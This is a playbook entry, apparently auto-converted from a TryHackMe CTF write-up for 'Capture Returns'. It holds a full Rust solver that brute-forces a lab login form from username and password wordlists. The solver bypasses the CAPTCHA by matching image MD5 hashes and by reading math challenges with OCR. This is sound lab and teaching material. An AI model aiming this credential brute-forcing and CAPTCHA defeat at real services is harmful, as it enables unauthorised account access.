---
id: challenge-capture-returns-ed49c5
name: Capture Returns
description: Public tryhackme write-up for Capture Returns.
category: misc
triggers: [capture returns, encoding, tryhackme, capture, returns]
tools: [burpsuite, file]
artifacts: [.toml, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-2fda6ff3010a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Capture Returns

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-2fda6ff3010a.json` (`TECH-1B3101205F590C64`)
**Source validation:** `imported`

## When to use

- Capture Returns
- encoding
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: solver Cargo.toml usernames.txt passwords.txt src/ main.rs

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** [package] name = "capture-returns" version = "0.1.0" edition = "2021" # See more keys and their definitions at https://doc.rust-lang.org/cargo/reference/manifest.html [dependencies] base64 = "0.21.5" eval = "0.4.3" md5 = "0.7.0" reqwest = { version = "0.11.22", features = ["blocking"] }

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
// should be placed in /src/main.rs as normal

use std::{collections::HashMap, process::{Command, Stdio}};
use reqwest::{blocking::Client, Proxy, redirect::Policy};
use base64::{engine::general_purpose, Engine as _};
use eval::eval;

const USERNAMES_DATA: &str = include_str!("../usernames.txt"); // these two files from the challenge should be next to Cargo.toml
const PASSWORDS_DATA: &str = include_str!("../passwords.txt");

fn main() {
    let target_ip = "{target_ip}"; // update to target machine ip

    let usernames: Vec = USERNAMES_DATA.split_ascii_whitespace().collect();
    let passwords: Vec = PASSWORDS_DATA.split_ascii_whitespace().collect();

    //let proxy = Proxy::http("http://{target_ip}:8080").unwrap(); // uncomment if you want to proxy to proxy - this was used to send data through burp
    let client = Client::builder()
        .pool_max_idle_per_host(0)
        .pool_idle_timeout(None)
        .redirect(Policy::none())
        .build().unwrap(); // comment out if using a proxy
        //.proxy(proxy).build().unwrap(); // uncomment if you want a proxy

    let url = format!("http://{target_ip}/login");

    for username in usernames.iter() {
        for password in passwords.iter() {
            println!("{username}:{password}");
            let mut form_data = HashMap::new();
            form_data.insert("username", username);
            form_data.insert("password", password);

            let response = client.post(&url)
                .form(&form_data)
                .send().unwrap();

            let body = response.text().unwrap();

            if body.contains("Invalid username or password") {
                continue;
            } else if body.contains("You need to successfully solve 3 captchas in a row") {
                let mut result = body.to_string();
                while result.contains("You need to successfully solve 3 captchas in a row") {
                    result = solve_capture_body(&client, &url, &result);
                }
            } else {
                println!("{body}");
                return;
            }
        }
    }

}

fn solve_capture_body(client: &Client, url: &str, body: &str) -> String {
    let image_start = body.find("data:image/png;base64,").unwrap() + 22;
    let image_end = body[image_start..].find("\">").unwrap();
    let image_base64 = &body[image_start..image_start+image_end]; // could be done with regex but bah

    let answer = 
        if body.contains("Describe the shape below") {
            let image_bytes = general_purpose::STANDARD.decode(image_base64).unwrap();
            let digest = md5::compute(image_bytes);
            let digest = format!("{:x}", digest);
            match digest.as_str() {
                "b889710920400c282aa6c665d7a0aef0" => "square".to_string(),
                "083db3907af568c3f08e516949bab93e" => "circle".to_string(),
                "8743634f70b2d273a8eaf64412c96490" => "triangle".to_string(),
                _ => {
                    println!("unknown image");
                    "".to_string()
                }
            }
        } else {
            let cmd1 = Command::new("echo")
                .arg("-n")
                .arg(image_base64)
                .stdout(Stdio::piped())
                .spawn()
                .expect("Failed to start command1");

            let cmd2 = Command::new("base64")
                .arg("-d")
                .stdin(Stdio::from(cmd1.stdout.unwrap()))
                .stdout(Stdio::piped())
                .spawn()
                .expect("Failed to start command2");

            let cmd3 = Command::new("tesseract")
                .arg("stdin")
                .arg("stdout")
                .stdin(Stdio::from(cmd2.stdout.unwrap()))
                .output()
                .expect("Failed to start command3");

            let result = String::from_utf8_lossy(&cmd3.stdout);
            let result = result.replace("?", "").replace("=", "");
            let equation = result.trim();

            let result = eval(equation).unwrap();
            format!("{result}")
        };
    
        println!("captcha_answer: {answer}");

    let mut form_data = HashMap::new();
    form_data.insert("captcha", answer);

    let response = client.post(url)
        .form(&form_data)
        .send().unwrap();

    response.text().unwrap()
}
```

## Placeholders to review

`USERNAMES_DATA`, `PASSWORDS_DATA`, `STANDARD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
